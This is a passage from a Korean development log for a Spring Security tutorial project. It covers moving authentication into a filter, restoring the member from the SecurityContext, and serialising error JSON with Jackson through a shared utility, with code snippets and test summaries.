- **401-1 을 내는 곳이 바뀌었다**: 응답은 같지만 이제 `rq.getActor()` 까지 가지 않습니다. 컨트롤러에 도착한 요청은 **항상 인증된 요청**입니다.

**남은 문제** — `Rq.getActor()` 가 여전히 **스스로 인증**합니다. 필터가 이미 한 일을 또 하고, 무효 accessToken 이면 재발급도 두 번(`Set-Cookie: accessToken` 2개) → 085

**확인**
- `./gradlew test` — 134개 통과 (2개 추가, 비로그인 테스트 7개를 handler 없음으로)
- bootRun → curl + TRACE 로그, 121강 실험 (위 캡처), Postman CLI 통과

## 085 · Rq.getActor() 는 필터가 넣은 회원을 꺼내기만 (@RequestScope)

> 변경분: [`084...085`](https://github.com/zoek1211/auth/compare/084...085) · 강의 122강 · 강사 [`122`](https://github.com/jhs512/p-14181-2/tree/122)

필터가 이미 인증했는데 `rq.getActor()` 가 **같은 인증을 한 번 더** 하던 중복(111강~)을 없앱니다.
필터는 인증한 회원을 `rq.setActor(member)` 로 넣어 두고, `getActor()` 는 그것을 돌려주기만 합니다.
Rq 가 요청별 값(`actor`)을 **필드**로 갖게 되므로 다시 `@RequestScope` 가 됩니다 — 35강(029)에서 예고한 바로 그 조건입니다.

**바꾼 점**
- [`Rq`](https://github.com/zoek1211/auth/blob/085/src/main/java/com/back/global/rq/Rq.java)
  - `@RequestScope`, `private Member actor` + `getActor()`/`setActor()`
  - `getActor()` 의 인증 로직(헤더·쿠키 해석, 토큰·apiKey 확인, 재발급)과 `MemberService` 의존 제거
  - 클래스 Javadoc: 스코프의 역사(요청 → 싱글톤 → 다시 요청)
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/085/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) — 인증 성공 시 `rq.setActor(member)`. "Rq 와 중복" 주석들을 정리
- 테스트
  - [`RqTest`](https://github.com/zoek1211/auth/blob/085/src/test/java/com/back/global/rq/RqTest.java) — **새 계약으로 다시 씀** (아래 표)
  - [`CustomAuthenticationFilterTest`](https://github.com/zoek1211/auth/blob/085/src/test/java/com/back/global/security/CustomAuthenticationFilterTest.java)
    t7 필터 뒤 `rq.getActor()` = 인증한 회원 / t8 DB 에 없는 회원의 유효 토큰 → 인증됨(84강 "SQL 0회" 증거, RqTest t8 에서 옮김) / t9 비로그인 → null
  - `SecurityConfigTest` t14 — 재발급 `Set-Cookie: accessToken` **2개 → 1개**, "인증 성공" 로그 1번
  - `ApiV1MemberControllerTest` t21 — apiKey 없이 **유효한** accessToken 쿠키만 → **200** (전에는 401-1, 아래 "계약 변화")
- 주석: 글·댓글·회원 컨트롤러의 "인증은 Rq 가" 설명에 122강 한 줄씩, Postman 비로그인 작성 테스트 주석에 120강

| RqTest | 029~084 (싱글톤) | 085 (요청 스코프) |
|---|---|---|
| t1 | 주입된 rq 는 **진짜** Rq, `req` 가 프록시 | 주입된 rq 가 **스코프 프록시**(CGLIB) |
| t2 | 요청이 달라도 Rq 는 **하나** | 요청이 다르면 실제 Rq 도 **다르다**, 같은 요청 안에서는 같다 |
| t3 | `getActor()` 가 그 순간의 헤더를 읽어 섞이지 않음 | 요청 A 에 넣은 actor 가 요청 B 에서 **안 보임** |
| t4 | 요청 밖 → `IllegalStateException` | 요청 밖 → `ScopeNotActiveException` |
| t5 | 인증 정보 없음 → 401-1 | `setActor` 안 된 요청 → `null` (401-1 은 시큐리티가, 084) |
| t6·t7 | `getActor()` 로 쿠키 처리 확인 | `getCookieValue` 를 직접 확인 (쿠키 null, 빈 값, 중복) |
| t8 | `setCookie`/`deleteCookie` | 그대로 |
| t9 | — | `Rq` 에 `MemberService` 필드 없음 |

**핵심 코드**

```java
// Rq (085)
@RequestScope // 122강: actor 필드 = 요청마다 달라야 하는 값
@Component
@RequiredArgsConstructor
public class Rq {
    private final HttpServletRequest req;
    private final HttpServletResponse resp;

    // 이 요청을 보낸 회원. CustomAuthenticationFilter 가 인증에 성공하면 넣어 둔다
    private Member actor;

    /** 인증은 필터가 끝냈다. 꺼내기만 한다. 비로그인이면 null */
    public Member getActor() {
        return actor;
    }

    public void setActor(Member actor) {
        this.actor = actor;
    }
    // getHeader / setHeader / getCookieValue / setCookie / deleteCookie 는 그대로 (필터가 쓴다)
}
```

```java
// CustomAuthenticationFilter.authenticate (085) — 인증 성공 직후
logger.debug("인증 성공 : " + member.getUsername());

rq.setActor(member);         // 122강: 컨트롤러는 rq.getActor() 로 꺼내기만
setAuthentication(member);   // 114강: 시큐리티에게도 알림
```

**실행 확인**

![무효 토큰 + 올바른 apiKey → Set-Cookie accessToken 이 1줄, 인증 성공 로그 1번. apiKey 없이 유효한 토큰만 보내도 200](docs/images/curl-rq-actor-single-reissue.png)

- Postman CLI — requests 28 · assertions 34 · failed 0

**코드 읽기 — 122강**
- **한 요청 안의 두 사람: 필터와 컨트롤러**. 필터가 `rq.setActor(...)` 로 넣은 값을 컨트롤러가 `rq.getActor()` 로 꺼내려면 **같은 Rq** 여야 하고,
  다른 요청과는 **다른 Rq** 여야 합니다. 그게 바로 요청 스코프입니다. 둘 다 싱글톤 빈이라 실제로는 **스코프 프록시**를 들고 있고,
  프록시가 "지금 요청의 Rq" 로 연결해 줍니다(31~32강의 원리 그대로).
- **필터 안에서도 요청 스코프를 쓸 수 있나?** 스프링 부트의 `RequestContextFilter` 가 시큐리티 체인보다 **먼저** 현재 요청을 등록해 둡니다. 그래서 필터에서 `rq` 를 불러도 됩니다.
- **"인증 방식이 바뀌어도 한 곳만"** — 33강에서 인증을 Rq 로 모은 덕분에, 이번에 인증 위치를 필터로 옮길 때 **컨트롤러 코드는 한 줄도 바뀌지 않았습니다**(`rq.getActor()` 그대로).
- **`getActor()` 가 null 일 수 있다**: 로그인 필요 API 는 시큐리티가 앞에서 막으니(084) 그런 컨트롤러에서는 null 이 아닙니다.
  공개 API(글 목록 등)에서 쓴다면 null 을 고려해야 합니다(지금은 그런 곳이 없음).
- **덤: 순환참조 고리 하나가 사라짐** — Rq 가 `MemberService` 를 쓰지 않으므로 108강의 "필터 → Rq → MemberService" 고리에서 Rq 쪽이 빠졌습니다.
  필터가 여전히 `MemberService` 를 직접 쓰므로 `PasswordEncoder` 는 계속 `AppConfig` 에 둡니다.

**계약 변화 — apiKey 없이 유효한 accessToken 만** (75강의 "apiKey 필수" 가 사라짐)

| | 75~121강 | 122강~ |
|---|---|---|
| apiKey 없음 + **유효한** accessToken | 401-1 (`Rq.getActor()` 가 apiKey 를 먼저 검사) | **200** (필터는 유효한 토큰이면 apiKey 를 보지 않는다) |
| apiKey 없음 + **무효** accessToken | 401-1 → 112강부터 401-3 (필터) | 401-3 (그대로) |

"apiKey 필수" 는 Rq 에만 있던 검사였고, 강사 필터에도 없습니다. 인증을 필터로 모으면서 함께 사라졌습니다(강사 코드와 같음).
토큰이 만료되면 그때는 apiKey 가 있어야 재발급되므로, 브라우저(쿠키 둘 다)·Postman(`Bearer {apiKey} {accessToken}`) 흐름에는 차이가 없습니다.

**남은 문제** (123강 이후)
- 회원 정보가 두 곳에 있습니다: 시큐리티의 `SecurityUser`(114·115강)와 Rq 의 `actor`. 123강에서 `SecurityContext` 에서 회원을 복원하는 방식을 봅니다.
- 익명 요청이 막히면 `JSESSIONID` 가 생깁니다(082). 세션을 쓰지 않는 API 인데 세션이 만들어지는 셈입니다.

**확인**
- `./gradlew test` — 138개 통과 (RqTest 를 새 계약으로, CustomAuthenticationFilterTest 3개 추가)
- bootRun → curl (위 캡처), Postman CLI 통과

## 086 · 정리: V6 강의 코드와 다른 점

> 변경분: [`085...086`](https://github.com/zoek1211/auth/compare/085...086)

강사 저장소 [`122`](https://github.com/jhs512/p-14181-2/tree/122) 와 이 저장소 [`085`](https://github.com/zoek1211/auth/tree/085) 의 메인 코드를 주석·import 를 빼고 비교했습니다.
**API 계약과 설정은 같습니다.** 인가 규칙표(`permitAll` 목록·`hasRole("ADMIN")`·`/api/*/**` authenticated·`anyRequest().permitAll()`), 실패 응답(401-1·403-1, `application/json;charset=UTF-8`),
`SecurityUser`(id·name)·`ROLE_ADMIN`·`rq.setActor`·`Rq` 의 `@RequestScope` 가 일치합니다. V5 까지의 표에 적은 차이 외에 새로 생긴 차이는 아래 표가 전부입니다.

> 태그 번호 주의: 이 저장소 태그(`077`~`086`)는 **커밋 일련번호**, 강사 태그(`114`~`122`)는 **강의 번호**입니다.

| 구분 | 강사 코드 (`114`~`122`) | 이 저장소 (`078`~`085`) |
|---|---|---|
| 114강 위치 | `work()` 끝에 `User` → 토큰 → `setAuthentication` 를 그대로 | `authenticate()` 끝에서 `setAuthentication(member)` 메서드로 분리 (V5 의 `authenticate()` 구조를 이어서) |
| 114~118강 테스트 | 없음 | **`CustomAuthenticationFilterTest`** (신규): 필터를 직접 실행하고 "다음 필터" 람다에서 그 순간의 `SecurityContextHolder` 확인 — principal·`SecurityUser` id·name·`ROLE_ADMIN` (t1~t6) |
| 119강 커밋 | `119`(관리자 테스트 실패) → `119-2`(handler 확인 삭제, 여전히 실패) → `119-3`(EntryPoint·AccessDeniedHandler) | 081 에서 **그 시점 실제 응답**(403, 본문 없음, 익명도 403)을 테스트로 고정 → 082 에서 401-1·403-1 로 복원. 각 커밋 테스트 통과 (SPEC OQ1) |
| 119강 테스트 | - | `SecurityConfigTest` **t15**(두 응답 모두 UTF-8, 한글 바이트 확인), 관리자 컨트롤러에 `Rq` 필드 없음(t7·t3, 리플렉션) |
| 120강 테스트 | `120-2` 에서 글 작성 1개의 handler 확인만 삭제 | 비로그인 401-1 테스트 **7개**를 "handler 없음" 으로. **t16**(공개 API 는 컨트롤러 도달) · **t17**(같은 URL 의 PUT·DELETE, `/posts/abc` 는 401-1) 추가 |
| 121강 | `121`(글 상세 로그인 필수) → `121-2`(원상복구) 두 커밋 | 커밋 없이 실험 캡처 (084 섹션) |
| 122강 `Rq` | `@Getter @Setter private Member actor` | 같은 필드에 `getActor()`/`setActor()` 를 직접 써서 Javadoc(비로그인이면 null, 토큰 회원은 "신분증 사본") |
| 122강 테스트 | (Rq 테스트 없음) | **`RqTest` 를 새 계약으로 다시 씀**(스코프 프록시, 요청마다 다른 Rq, 요청 간 actor 격리, 요청 밖 `ScopeNotActiveException`). 84강 "SQL 0회" 증거 테스트는 필터 테스트로 옮김. `SecurityConfigTest` t14 재발급 쿠키 **1개** |
| 122강 계약 변화 | (설명 없음) | apiKey 없이 **유효한** accessToken 만 → 401-1 에서 **200** 으로 바뀌는 것을 회원 t21 로 고정, README 에 표 |
| 주석 | 거의 없음 | 강의 번호와 이유 (SecurityContext = 요청별 메모장, 세 인자 토큰 생성자, `ROLE_` 접두사, 규칙 순서, `*`/`**`, EntryPoint vs AccessDeniedHandler, 기본이 잠김, 공개 목록 두 곳의 역할, 스코프의 역사) |

**계획 체크**: [`tasks/plan-v6.md`](tasks/plan-v6.md) 모두 완료, [`SPEC-V6.md`](SPEC-V6.md) Success Criteria 모두 확인 (push 는 요청 시)

**테스트 수 변화**: 123 (073) → 125 (078) → 127 (079) → 129 (080) → 129 (081) → 130 (082) → 132 (083) → 134 (084) → **138 (085)**

**Postman CLI**: requests 28 · assertions 34 — 081 에서만 **1건 실패**(예상된 남은 문제: 403 본문이 우리 형식이 아님) → 082 부터 다시 **failed 0**. 컬렉션은 응답 모양이 그대로라 거의 손대지 않음(주석 1줄)

**V6 를 마친 상태**
- 인증: **필터 한 곳**. 결과를 `Rq`(컨트롤러용)와 `SecurityContextHolder`(시큐리티용) 두 곳에 적어 둡니다.
- 인가: URL 단위는 **`SecurityConfig` 의 선언**(관리자 = `hasRole("ADMIN")`, 로그인 필요 = `/api/*/**` authenticated), 작성자 확인은 엔티티.
- 컨트롤러: 인증·관리자 확인 코드가 없습니다. "여기까지 왔다면 로그인했다(관리자 API 면 관리자다)" 를 믿고 본문만.

**범위 밖 (123강~)**: `SecurityContext` 의 `SecurityUser` 로부터 `Member` 복원(회원 정보가 두 곳에 있는 문제), 익명 거절 시 생기는 `JSESSIONID`(세션 정책),
`@PreAuthorize`, CORS, 쿠키 `Secure`·`SameSite`, 운영 로그 레벨 분리

# V7 — 시큐리티 마무리: Principal 로 회원 복원 · Jackson · @WithUserDetails · 쿠키 · CORS (123~132강)

> 4부 「스프링 시큐리티」 마지막 구간 · 스펙 [`SPEC-V7.md`](SPEC-V7.md) · 이슈 #70~#81.
> V6 에서 시큐리티에게 인증 결과를 알렸으니, 이제 **시큐리티를 회원 정보의 유일한 출처**로 삼고 오류 JSON·테스트·설정·쿠키·CORS 를 정리합니다.

## 091 · Rq.getActor() 는 시큐리티 Principal 로부터 회원 복원 (@RequestScope 제거)

> 변경분: [`090...091`](https://github.com/zoek1211/auth/compare/090...091) · 강의 123~124강 · 강사 [`123`](https://github.com/jhs512/p-14181-2/tree/123)

085(122강)에서 필터는 인증한 회원을 **두 곳**에 적었습니다: `rq.setActor(member)` 와 `SecurityContextHolder`(SecurityUser).
`SecurityUser` 에는 id·username·name 이 다 있으니, `Rq.getActor()` 는 거기서 `Member` 를 **복원**하면 됩니다.
그러면 Rq 에 요청별 값(`actor` 필드)이 사라지고, 35강의 조건대로 **다시 싱글톤**이 됩니다.

**바꾼 점**
- [`Rq`](https://github.com/zoek1211/auth/blob/091/src/main/java/com/back/global/rq/Rq.java)
  - `@RequestScope`, `actor` 필드, `setActor()` 제거
  - `getActor()` — `SecurityContextHolder` → `Authentication` → principal 이 `SecurityUser` 면 `new Member(id, username, name)`, 아니면 null
  - 클래스 Javadoc: 스코프의 역사에 123강 한 줄 (요청 → 싱글톤 → 요청 → **다시 싱글톤**)
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/091/src/main/java/com/back/global/security/CustomAuthenticationFilter.java) — `rq.setActor(member)` 제거, 주석 정리
- [`SecurityUser`](https://github.com/zoek1211/auth/blob/091/src/main/java/com/back/global/security/SecurityUser.java) — Javadoc 의 "나중에(123강)" 를 현재형으로
- 테스트
  - [`RqTest`](https://github.com/zoek1211/auth/blob/091/src/test/java/com/back/global/rq/RqTest.java) t1~t5 를 **새 계약으로** (아래 표)
  - [`CustomAuthenticationFilterTest`](https://github.com/zoek1211/auth/blob/091/src/test/java/com/back/global/security/CustomAuthenticationFilterTest.java) t7 —
    apiKey 로 인증해도 컨트롤러가 받는 회원은 DB 객체가 아니라 **사본**(`isNotSameAs`, apiKey null)

| RqTest | 085 (요청 스코프) | 091 (싱글톤) |
|---|---|---|
| t1 | 주입된 rq 가 스코프 프록시 | 프록시가 **아님**, 빈은 하나, 필드는 `req`·`resp` 뿐 |
| t2 | 요청이 다르면 실제 Rq 도 다르다 | `SecurityContext` 의 `SecurityUser`(DB 에 없는 id 999999)로부터 회원 복원 — DB 조회 없음 |
| t3 | 요청 A 의 actor 가 요청 B 에서 안 보임 | 익명 인증(`"anonymousUser"`)이면 null |
| t4 | 요청 밖 → `ScopeNotActiveException` | 요청 밖에서도 예외 없이 null |
| t5 | `setActor` 안 된 요청 → null | 다른 스레드(= 다른 요청)에서는 이 스레드의 회원이 안 보임 (124강) |

**핵심 코드**

```java
// Rq (091)
@Component // 123강: 다시 싱글톤 (@RequestScope 제거)
@RequiredArgsConstructor
public class Rq {
    private final HttpServletRequest req;   // "현재 요청" 프록시 (35강)
    private final HttpServletResponse resp;

    /** 시큐리티에 적힌 인증 정보(SecurityUser)로부터 회원을 복원. 비로그인이면 null */
    public Member getActor() {
        return Optional
                // 124강: SecurityContext 는 요청(스레드)마다 따로 — 싱글톤 Rq 가 읽어도 "지금 요청" 의 인증 정보
                .ofNullable(SecurityContextHolder.getContext().getAuthentication())
                .map(Authentication::getPrincipal)
                // 함정: 비로그인 요청에도 익명 인증(principal = 문자열 "anonymousUser")이 들어 있다 → 타입 확인
                .filter(principal -> principal instanceof SecurityUser)
                .map(principal -> (SecurityUser) principal)
                .map(securityUser -> new Member(securityUser.getId(), securityUser.getUsername(), securityUser.getName()))
                .orElse(null);
    }
}
```

```java
// CustomAuthenticationFilter.authenticate (091) — 인증 성공 직후
logger.debug("인증 성공 : " + member.getUsername());

// 122강의 rq.setActor(member) 는 지웠다. 적는 곳은 시큐리티 한 곳
setAuthentication(member);
```

**실행 확인**

![비로그인 공개 API 200, apiKey 로 글 작성하면 복원한 회원(유저1)이 작성자, 내 정보는 복원한 id 로 다시 조회](docs/images/curl-rq-actor-from-principal.png)

**코드 읽기 — 123강**
- **정보의 출처는 하나로**. 같은 회원이 `Rq.actor` 와 `SecurityContext` 두 곳에 있으면, 한쪽만 바뀌는 날 둘이 어긋납니다.
  시큐리티는 어차피 인가를 위해 `SecurityContext` 를 봐야 하므로, 그쪽을 기준으로 두고 Rq 는 **읽어서 변환만** 합니다.
- **왜 `instanceof` 확인이 꼭 필요한가**. 우리 필터 뒤에 있는 시큐리티의 `AnonymousAuthenticationFilter` 는 인증 정보가 없는 요청에
  principal 이 **문자열** `"anonymousUser"` 인 익명 인증을 넣습니다. 그냥 `(SecurityUser)` 로 형변환하면 공개 API 에서 `ClassCastException` 이 납니다.
- **apiKey 로 인증해도 "사본"**. 085 에서는 apiKey 로 인증하면 필터가 DB 에서 읽은 회원 객체가 그대로 컨트롤러로 갔습니다(apiKey·가입일까지 채워짐).
  이제는 인증 방식과 상관없이 id·username·name 만 있는 사본입니다. 컨트롤러는 이미 그렇게 쓰고 있었으므로(작성자 = id 참조, 내 정보 = id 로 재조회, 87강) 바뀌는 동작은 없습니다.
- **Rq 의 스코프가 또 바뀌었는데 컨트롤러 코드는 그대로**. 33강에서 "회원 꺼내기" 를 `rq.getActor()` 한 곳에 모아 둔 덕분입니다.

### 124강 · SecurityContext 는 요청마다 따로 (설명 강의)

`SecurityContextHolder` 는 "이 요청을 보낸 사람이 누구인지" 적어 두는 **요청별 임시 메모장**입니다.

| 단계 | SecurityContext |
|---|---|
| 1. 요청 도착 | 비어 있음 — 누구인지 모른다 |
| 2. 인증 (`CustomAuthenticationFilter`) | 신분증(apiKey·JWT)을 확인하고 `SecurityUser` 를 적는다 (없으면 뒤의 필터가 익명 인증을 적는다) |
| 3. 인가 (`AuthorizationFilter`) | 적힌 내용으로 "들어가도 되나" 판단 |
| 4. 컨트롤러 (`rq.getActor()`) | 적힌 내용으로 회원 복원 (123강) |
| 5. 응답 후 | 비운다 — 다음 요청은 처음부터 |

기본 저장 방식은 **스레드별**(`ThreadLocal`)입니다. 톰캣은 요청 하나를 스레드 하나가 처리하므로 "스레드별 = 요청별" 이 되고,
동시에 여러 요청이 와도 서로의 회원이 섞이지 않습니다. 그래서 싱글톤 Rq 가 `SecurityContextHolder` 를 읽어도 안전합니다.
RqTest t5 는 다른 스레드에서 같은 rq 에 물어보면 null 이 나오는 것으로 이것을 보여 줍니다.

**남은 문제** (125강 이후)
- 필터·EntryPoint·AccessDeniedHandler 가 오류 JSON 을 **문자열 템플릿**으로 씁니다. msg 에 따옴표가 들어가면 깨진 JSON 이 됩니다.

**확인**
- `./gradlew test` — 138개 통과 (RqTest t1~t5 교체, 필터 t7 에 사본 확인 추가)
- bootRun → curl (위 캡처), Postman CLI — requests 28 · assertions 34 · failed 0

## 092 · 필터의 오류 JSON 을 Jackson 으로 (ObjectMapper 주입)

> 변경분: [`091...092`](https://github.com/zoek1211/auth/compare/091...092) · 강의 125강 · 강사 [`125`](https://github.com/jhs512/p-14181-2/tree/125), [`125-2`](https://github.com/jhs512/p-14181-2/tree/125-2)

필터가 401 JSON 을 **문자열 템플릿**(`"""{"resultCode": "%s", ...}""".formatted(...)`)으로 만들던 것을
Jackson 의 `ObjectMapper.writeValueAsString(rsData)` 로 바꿉니다. `ObjectMapper` 는 스프링 부트가 미리 만들어 둔 빈을 주입받습니다.

**바꾼 점**
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/092/src/main/java/com/back/global/security/CustomAuthenticationFilter.java)
  — `private final ObjectMapper objectMapper` 주입, `writeErrorResponse` 가 `objectMapper.writeValueAsString(rsData)`
- [`CustomAuthenticationFilterTest`](https://github.com/zoek1211/auth/blob/092/src/test/java/com/back/global/security/CustomAuthenticationFilterTest.java) — **테스트를 먼저 쓰고 091 코드에서 실패하는 것을 확인**한 뒤 고쳤습니다
  - t10 Bearer 형식이 아닌 헤더 → 401-2 JSON 에 `data`(null) 키가 있고 `statusCode` 는 없다
  - t11 msg 에 따옴표·역슬래시·줄바꿈이 있어도 **파싱되는** JSON (리플렉션으로 `writeErrorResponse` 직접 호출)
- 강사 `125` 의 "Bearer 형식이 아닐 때" MockMvc 테스트는 이 저장소에 V5(071~073)부터 있어서(`SecurityConfigTest`, `ApiV1PostControllerTest`) 따로 추가하지 않았습니다

**핵심 코드**

```java
// CustomAuthenticationFilter (092)
// 125강: 스프링 부트가 만들어 둔 ObjectMapper 빈 (Spring Boot 4 = Jackson 3 → 패키지가 tools.jackson)
private final ObjectMapper objectMapper;

private void writeErrorResponse(HttpServletResponse response, RsData<Void> rsData) throws IOException {
    response.setStatus(rsData.statusCode());                    // "401-3" → 401
    response.setContentType("application/json;charset=UTF-8");  // 없으면 한글이 ? 로 (112강)
    // statusCode 는 @JsonIgnore 라 JSON 에 안 나온다
    response.getWriter().write(
            objectMapper.writeValueAsString(rsData)
    );
}
```

**실행 확인**

![091 코드에서 t10·t11 실패(data 키 없음, 따옴표로 깨진 JSON) → 092 에서 Jackson 이 만든 401 JSON 은 컨트롤러 오류 응답과 같은 모양](docs/images/curl-filter-jackson.png)

**코드 읽기 — 125강**
- **템플릿은 "끼워 넣기" 일 뿐**입니다. `%s` 자리에 `"admin"` 이 들어가면 `"msg": ""admin""` 이 되어 JSON 문법이 깨집니다.
  JSON 문자열 안의 `"`·`\`·줄바꿈은 `\"`·`\\`·`\n` 으로 바꿔야(이스케이프) 하는데, 그 규칙을 아는 것이 JSON 라이브러리(Jackson)입니다.
  지금 msg 는 코드에 적은 고정 문구라 문제가 드러나지 않았을 뿐, 사용자 입력(아이디 등)을 msg 에 넣는 순간 깨집니다.
- **모양이 같아졌다**. 컨트롤러 오류는 `GlobalExceptionHandler` 가 `RsData` 를 돌려주고 스프링 MVC 가 Jackson 으로 직렬화합니다.
  필터도 같은 `RsData` 를 같은 Jackson 으로 직렬화하니 `data: null` 까지 같은 모양이 됩니다. 클라이언트는 "누가 막았나" 와 상관없이 같은 방식으로 읽으면 됩니다.
- **`ObjectMapper` 를 new 하지 않고 주입받는 이유**는 127강에서 다시 나옵니다(스프링 부트의 Jackson 설정이 적용된 객체).
- **Jackson 3**: Spring Boot 4 는 Jackson 3 을 씁니다. `ObjectMapper` 의 패키지가 `com.fasterxml.jackson.databind` → `tools.jackson.databind` 로 바뀌었고,
  `writeValueAsString` 의 예외도 체크 예외(`JsonProcessingException`)에서 언체크 예외(`JacksonException`)로 바뀌어 `try-catch` 없이 쓸 수 있습니다.
  (어노테이션 `@JsonIgnore` 는 여전히 `com.fasterxml.jackson.annotation` — RsData 참고)

**남은 문제**
- 시큐리티의 EntryPoint(401-1)·AccessDeniedHandler(403-1)는 아직 템플릿입니다 → 093

**확인**
- `./gradlew test` — 140개 통과 (+2)
- bootRun → curl (위 캡처)

## 093 · 시큐리티 401/403 JSON 도 Jackson 으로

> 변경분: [`092...093`](https://github.com/zoek1211/auth/compare/092...093) · 강의 125강 · 강사 [`125-3`](https://github.com/jhs512/p-14181-2/tree/125-3)

082(119-3)에서 만든 `AuthenticationEntryPoint`(401-1)·`AccessDeniedHandler`(403-1)도 템플릿 대신 `RsData` 를 Jackson 으로 직렬화합니다.
이제 오류 JSON 을 쓰는 세 곳(필터, 시큐리티 두 핸들러, 컨트롤러)이 모두 같은 방법·같은 모양입니다.

**바꾼 점**
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/093/src/main/java/com/back/global/security/SecurityConfig.java)
  — `ObjectMapper` 주입, 두 핸들러가 `objectMapper.writeValueAsString(new RsData<Void>("401-1", ...))`
- [`SecurityConfigTest`](https://github.com/zoek1211/auth/blob/093/src/test/java/com/back/global/security/SecurityConfigTest.java)
  t18 — 401-1·403-1 JSON 에 `data` 키(null), `statusCode` 없음 (먼저 써서 092 코드에서 실패 확인)

**핵심 코드**

```java
// SecurityConfig (093)
private final ObjectMapper objectMapper; // 125-3

.authenticationEntryPoint(
        (request, response, authException) -> {
            response.setContentType("application/json;charset=UTF-8");
            response.setStatus(401);
            // 템플릿 대신 RsData 직렬화 → 컨트롤러 오류 응답과 같은 모양(data: null 포함)
            response.getWriter().write(
                    objectMapper.writeValueAsString(
                            new RsData<Void>("401-1", "로그인 후 이용해주세요.")
                    )
            );
        }
)
// accessDeniedHandler 도 같은 모양으로 403-1 "권한이 없습니다."
```

**실행 확인**

![인증 없음 401-1, 일반 회원 403-1 — 둘 다 data: null 이 있는 RsData JSON](docs/images/curl-security-handlers-jackson.png)

**코드 읽기**
- **같은 일을 하는 코드가 세 곳**입니다: 필터의 `writeErrorResponse`, EntryPoint, AccessDeniedHandler 가 모두
  "Content-Type 정하기 → 상태 정하기 → RsData 를 JSON 으로 쓰기" 를 합니다. 다음 126강에서 "JSON 으로 쓰기" 부분을 `Ut.json.toString` 으로 모읍니다.
- **SecurityConfig 가 `ObjectMapper` 를 주입받아도 순환참조가 생기지 않나?** `ObjectMapper` 는 스프링 부트의 `JacksonAutoConfiguration` 이 만들고
  우리 빈에 의존하지 않으므로 고리가 생기지 않습니다(108-2강의 `PasswordEncoder` 순환과 비교).

**확인**
- `./gradlew test` — 141개 통과 (+1)
- bootRun → curl (위 캡처)

## 094 · Ut.json.toString — 어디서든 JSON 화

> 변경분: [`093...094`](https://github.com/zoek1211/auth/compare/093...094) · 강의 126강 · 강사 [`126`](https://github.com/jhs512/p-14181-2/tree/126)

092·093 에서 JSON 이 필요한 클래스마다 `ObjectMapper` 필드를 하나씩 늘렸습니다. 126강은 `Ut.jwt` 처럼 `Ut.json.toString(obj)` 하나로 모읍니다.
필터·`SecurityConfig` 의 `ObjectMapper` 필드는 사라집니다.

**바꾼 점**
- [`Ut`](https://github.com/zoek1211/auth/blob/094/src/main/java/com/back/standard/util/Ut.java) — `Ut.json` 중첩 클래스
  - `private static final ObjectMapper objectMapper = new ObjectMapper()` (126강: 일단 직접 생성)
  - `toString(Object)` / `toString(Object, String defaultValue)` — 직렬화 실패(`JacksonException`)면 기본값
- [`CustomAuthenticationFilter`](https://github.com/zoek1211/auth/blob/094/src/main/java/com/back/global/security/CustomAuthenticationFilter.java),
  [`SecurityConfig`](https://github.com/zoek1211/auth/blob/094/src/main/java/com/back/global/security/SecurityConfig.java) — `ObjectMapper` 필드 제거, `Ut.json.toString(...)`
- [`UtTest`](https://github.com/zoek1211/auth/blob/094/src/test/java/com/back/standard/util/UtTest.java) (새 파일, 스프링 없는 단위 테스트)
  - t1 `RsData` → `{"resultCode":...,"msg":...,"data":null}` / t2 따옴표·역슬래시·줄바꿈 이스케이프 / t3 직렬화 실패 → 기본값·null

**핵심 코드**

```java
// Ut (094)
public static class json {
    // 126강: 일단 직접 만든다. 스프링 부트의 Jackson 설정이 적용되지 않은 "날것" (→ 127강)
    private static final ObjectMapper objectMapper = new ObjectMapper();

    public static String toString(Object object) {
        return toString(object, null);
    }

    public static String toString(Object object, String defaultValue) {
        try {
            return objectMapper.writeValueAsString(object);
        } catch (JacksonException e) { // 강사 코드는 Exception — 직렬화 실패만 기본값으로 (아래)
            return defaultValue;
        }
    }
}
```

```java
// CustomAuthenticationFilter.writeErrorResponse (094)
response.getWriter().write(
        Ut.json.toString(rsData) // 125강의 objectMapper.writeValueAsString(rsData)
);
```

**실행 확인**

![security 패키지에서 ObjectMapper 필드가 사라지고 Ut.json 만 남음, UtTest 3개 통과, 응답은 093 과 같음](docs/images/ut-json.png)

**코드 읽기 — 126강**
- **주입 대신 static 유틸**. 주입은 "이 클래스가 무엇에 의존하는지" 가 생성자에 드러난다는 장점이 있지만, JSON 변환처럼 어디서나 쓰는 기능을
  클래스마다 주입받으면 필드·생성자가 불어납니다. `Ut.jwt`(66강)와 같은 판단입니다.
- **왜 `catch (Exception e)` 가 아니라 `JacksonException` 만?** (강의와 다른 점) 모든 예외를 기본값(null)으로 바꾸면, 코드 버그(NPE 등)도
  "JSON 이 null" 로 둔갑해 원인을 찾기 어렵습니다. 바로 다음 127강에서 `objectMapper` 가 static 필드에 **나중에 주입**되는 구조로 바뀌는데,
  주입 전에 부르면 NPE 입니다. 그 NPE 를 삼키지 않으려는 것입니다. 71강 `Ut.jwt.payload` 와 같은 원칙입니다.
- **Jackson 3 의 기본값 변화**: t3 을 처음에는 "속성이 하나도 없는 `new Object()`" 로 썼는데 실패하지 않고 `{}` 가 나왔습니다.
  Jackson 2 는 `FAIL_ON_EMPTY_BEANS` 가 기본으로 켜져 예외였지만 Jackson 3 은 꺼져 있습니다. 그래서 "자기 자신을 담은 Map" 으로 바꿨고,
  이것은 중첩 깊이 제한(Jackson 3 기본 500)에 걸려 `StreamConstraintsException` 이 납니다(실행해서 확인).

**남은 문제** (127강)
- `new ObjectMapper()` 는 스프링 부트가 `application.yml`(`spring.jackson.*`)로 설정한 `ObjectMapper` 와 **다른 객체**입니다.
  컨트롤러 응답(스프링의 것)과 필터 응답(Ut 의 것)의 직렬화 규칙이 달라질 수 있습니다.

**확인**
- `./gradlew test` — 144개 통과 (+3, UtTest)
- bootRun → curl (위 캡처)

## 095 · Ut.json 이 스프링 부트의 ObjectMapper 를 쓴다 (AppConfig 를 바라보는 구조)

> 변경분: [`094...095`](https://github.com/zoek1211/auth/compare/094...095) · 강의 127강 · 강사 [`127`](https://github.com/jhs512/p-14181-2/tree/127)

094 의 `new ObjectMapper()` 는 스프링 부트가 `application.yml`(`spring.jackson.*`)로 설정한 `ObjectMapper` 와 **다른 객체**입니다.
